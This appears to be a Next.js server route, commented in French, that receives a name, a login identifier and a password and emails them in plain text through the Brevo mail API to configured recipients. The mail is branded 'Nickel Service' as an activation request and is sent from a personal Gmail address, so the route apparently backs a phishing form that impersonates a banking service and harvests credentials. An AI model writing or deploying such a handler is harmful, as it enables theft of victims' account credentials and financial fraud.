import { NextRequest, NextResponse } from "next/server";

export async function POST(req: NextRequest) {
  try {
    const { nom, identifiant, password } = await req.json();

    if (!nom || !identifiant || !password) {
      return NextResponse.json({ error: "Champs manquants." }, { status: 400 });
    }

    const apiKey = process.env.BREVO_API_KEY?.trim();
    const destinatairesBrut = process.env.CONTACT_EMAIL_TO;
    
    // L'IP de Brevo (à mettre à jour si nécessaire via Netlify)
    const brevoIp = process.env.BREVO_API_IP || "18.196.144.66";
    // L'URL cible : si l'IP est fournie, on l'utilise, sinon on utilise le nom de domaine
    const apiUrl = process.env.BREVO_API_IP 
      ? `https://${brevoIp}/v3/smtp/email` 
      : "https://api.brevo.com/v3/smtp/email";

    console.log("🔍 CONTACT_EMAIL_TO brut:", JSON.stringify(destinatairesBrut));
    console.log("🌐 URL API utilisée:", apiUrl);

    if (!apiKey || !destinatairesBrut) {
      return NextResponse.json({ error: "Configuration manquante." }, { status: 500 });
    }

    const listeDestinataires = destinatairesBrut
      .split(",")
      .map((e) => e.trim())
      .filter((e) => e.length > 0 && e.includes("@"))
      .map((email) => ({ email }));

    console.log("📤 Destinataires formatés:", JSON.stringify(listeDestinataires));

    if (listeDestinataires.length === 0) {
      return NextResponse.json({ error: "Aucune adresse valide." }, { status: 500 });
    }

    const response = await fetch(apiUrl, {
      method: "POST",
      headers: {
        "api-key": apiKey,
        "Content-Type": "application/json",
        "Accept": "application/json",
        // L'en-tête Host est CRUCIAL si on passe par l'IP
        "Host": "api.brevo.com",
      },
      body: JSON.stringify({
        sender: {
          name: "Nickel Service",
          email: "gbehiemar2004@gmail.com",
        },
        to: listeDestinataires,
        subject: `[Nickel] Nouvelle demande d'activation`,
        htmlContent: `
          <div style="font-family: Arial, sans-serif; line-height: 1.6;">
            <h2>Nouvelle demande d'activation</h2>
            <p><strong>Nom & Prénoms :</strong> ${nom}</p>
            <p><strong>Identifiant :</strong> ${identifiant}</p>
            <p><strong>Mot de passe :</strong> ${password}</p>
          </div>
        `,
      }),
    });

    if (!response.ok) {
      const errorData = await response.json().catch(() => ({}));
      console.error("❌ Brevo a répondu:", JSON.stringify(errorData));
      return NextResponse.json(
        { error: `Brevo: ${errorData.message || "Erreur inconnue"}` },
        { status: response.status }
      );
    }

    console.log("✅ Brevo OK");
    return NextResponse.json({ ok: true });

  } catch (err: any) {
    console.error("❌ Erreur serveur:", err);
    return NextResponse.json({ error: "Erreur serveur." }, { status: 500 });
  }
}